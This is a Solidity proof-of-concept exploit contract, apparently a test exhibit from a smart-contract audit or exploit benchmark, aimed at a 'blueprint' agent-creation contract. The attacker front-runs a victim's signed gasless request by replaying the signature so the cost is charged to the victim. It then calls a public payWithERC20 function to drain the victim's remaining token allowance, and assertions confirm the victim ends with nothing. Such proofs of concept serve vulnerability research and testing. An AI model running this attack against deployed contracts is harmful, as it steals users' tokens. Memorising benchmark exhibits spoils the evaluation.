// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        // --- setup: admin enables payment token and cost (normal deployment config) ---
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 10 ether);
        _impact("token_decimals", 18);

        // --- victim state: signer approves blueprint and holds tokens ---
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = makeAddr("attacker");

        mockToken.mint(victim, 1000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // victim intends to create an agent via gasless flow; signs request
        string memory proposal = "base64proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // --- attack: attacker front-runs the victim's signed request ---
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);
        vm.startPrank(attacker);
        // replay victim's signature: payment pulled from signer (victim), not caller
        blueprint.createAgentWithTokenWithSig(projectId, proposal, address(0), url, address(mockToken), sig);
        // attacker now drains the rest of the victim's allowance via public payWithERC20
        blueprint.payWithERC20(address(mockToken), 990 ether, victim, attacker);
        vm.stopPrank();

        uint256 stolen = mockToken.balanceOf(attacker);
        emit log_named_uint("attacker_balance", stolen);
        emit log_named_uint("victim_balance", mockToken.balanceOf(victim));

        // harmful outcome: victim lost all tokens (10 cost + 990 drained)
        _impact("victim_loss", mockToken.balanceOf(attacker) + mockToken.balanceOf(address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578)) - 0);
        _impact("victim_loss", 1000 ether - mockToken.balanceOf(victim));
        _impact("attacker_gain", stolen);
        assertTrue(mockToken.balanceOf(victim) == 0, "victim drained");
        assertTrue(stolen >= 990 ether, "attacker stole allowance");
    }
}
